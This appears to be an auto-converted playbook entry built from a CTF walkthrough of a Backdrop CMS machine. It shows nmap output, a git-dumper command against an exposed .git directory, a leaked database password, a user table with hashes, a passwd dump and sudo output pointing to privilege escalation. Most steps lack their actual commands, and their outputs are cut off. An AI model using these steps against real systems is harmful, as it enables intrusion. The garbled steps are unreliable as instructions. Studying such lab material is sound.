---
id: challenge-walkthrough-d3b720
name: Walkthrough (796b91)
description: 1, Recon Page check And from the nmap scan, we can get the .git From the settings.php, I found a interesting credit here. $database = 'mysql://root:BackDropJ2024DS2024@127.0.0.1/backdrop'; We have get one of the valid password, so we want to try to get the valid username In this place, BackDropScan would be a good choice here, or we can also use burpsuite to check them. https://github.com/FisMatHack/BackDropScan.git Then we successfully get the valid username tiffany@dog.htb And we can also use tiffany@dog.htb:BackDropJ2024DS2024 to login to the dashboard. Let's enumerate the version of this C
category: misc
triggers: [walkthrough, general, ctf 11]
tools: [nmap, burpsuite, netcat, file, tcpdump, john, git]
artifacts: [.gz, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-7f0a87f86b7c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-7f0a87f86b7c.json` (`TECH-BE5C682ACE0A4FD0`)
**Source validation:** `imported`

## When to use

- Walkthrough
- general
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT STATE SERVICE VERSION 22/tcp open ssh OpenSSH 8.2p1 Ubuntu 4ubuntu0.12 (Ubuntu Linux; protocol 2.0) | ssh-hostkey: | 3072 97:2a:d2:2c:89:8a:d3:ed:4d:ac:00:d2:1e:87:49:a7 (RSA) | 256 27:7c:3c:eb:0f:26:e9:62:59:0f:0f:b1:38:c9:ae:2b (ECDSA) |_ 256 93:88:47:4c:69:af:72:16:09:4c:ba:77:1e:3b:3b:eb (ED25519) 80/tcp open http Apache httpd 2.4.41 ((Ubuntu)) | http-robots.txt: 22 disallowed entries (15 shown) | /core/ /profiles/ /README.md /web.config /admin | /comment/reply /filter/tips /node/add /s

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: # # robots.txt # # This file is to prevent the crawling and indexing of certain parts # of your site by web crawlers and spiders run by sites like Yahoo! # and Google. By telling these "robots" where not to go on your site, # you save bandwidth and server resources. # # This file will be ignored unless it is at the root of your host: # Used: http://example.com/robots.txt # Ignored: http://example.com/site/robots.txt # # For more information about the robots.txt standard, see: # http://www.robotstxt.org/robotstxt.html # # For syntax checking, see: # http://www.robotstxt.org/checker.html User-agent: * Crawl-delay: 10 # Directories Disallow: /core/ Disallow: /profiles/ # Files Disallow: /README.md Disallow: /web.config # Paths (clean URLs) Disallow: /admin Disallow: /comment/reply Disallow: /filter/tips Disallow: /node/add Disallow: /search Disallow: /user/register Disallow: /user/password Disallow: /user/login Disa

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
git-dumper http://{target_ip}:80/.git/ ./git-repo-dump

drwxrwxr-x 8 wither wither  4096 Mar  9 19:00 .
drwxrwxr-x 4 wither wither  4096 Mar  9 19:00 ..
drwxrwxr-x 7 wither wither  4096 Mar  9 19:00 .git
-rwxrwxr-x 1 wither wither 18092 Mar  9 19:00 LICENSE.txt
-rwxrwxr-x 1 wither wither  5285 Mar  9 19:00 README.md
drwxrwxr-x 9 wither wither  4096 Mar  9 19:00 core
drwxrwxr-x 7 wither wither  4096 Mar  9 19:00 files
-rwxrwxr-x 1 wither wither   578 Mar  9 19:00 index.php
drwxrwxr-x 2 wither wither  4096 Mar  9 19:00 layouts
-rwxrwxr-x 1 wither wither  1198 Mar  9 19:00 robots.txt
-rwxrwxr-x 1 wither wither 21732 Mar  9 19:00 settings.php
drwxrwxr-x 2 wither wither  4096 Mar  9 19:00 sites
drwxrwxr-x 2 wither wither  4096 Mar  9 19:00 themes
```

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: -------+------------+--------+----------+----------+---------+----------------------------+------------+ | uid | name | pass | mail | signature | signature_format | created | changed | access | login | status | timezone | language | picture | init | data | +-----+-------------------+---------------------------------------------------------+----------------------------+-----------+------------------+------------+------------+------------+------------+--------+----------+----------+---------+----------------------------+------------+ | 0 | | | | | NULL | 0 | 0 | 0 | 0 | 0 | NULL | | 0 | | NULL | | 1 | jPAdminB | $S$E7dig1GTaGJnzgAXAtOoPuaTjJ05fo8fH9USc6vO87T./ffdEr/. | jPAdminB@dog.htb | | NULL | 1720548614 | 1720584122 | 1720714603 | 1720584166 | 1 | UTC | | 0 | jPAdminB@dog.

### 5. Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** root:x:0:0:root:/root:/bin/bash daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin bin:x:2:2:bin:/bin:/usr/sbin/nologin sys:x:3:3:sys:/dev:/usr/sbin/nologin sync:x:4:65534:sync:/bin:/bin/sync games:x:5:60:games:/usr/games:/usr/sbin/nologin man:x:6:12:man:/var/cache/man:/usr/sbin/nologin lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin mail:x:8:8:mail:/var/mail:/usr/sbin/nologin news:x:9:9:news:/var/spool/news:/usr/sbin/nologin uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin proxy:x:13:13:proxy:/bin

### 6. Documented command 6

Run the documented command 6 and inspect its output. Documented artifact: Matching Defaults entries for johncusack on dog: env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin User johncusack may run the following commands on dog: (ALL : ALL) /usr/local/bin/bee

## Placeholders to review

`LICENSE`, `README`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
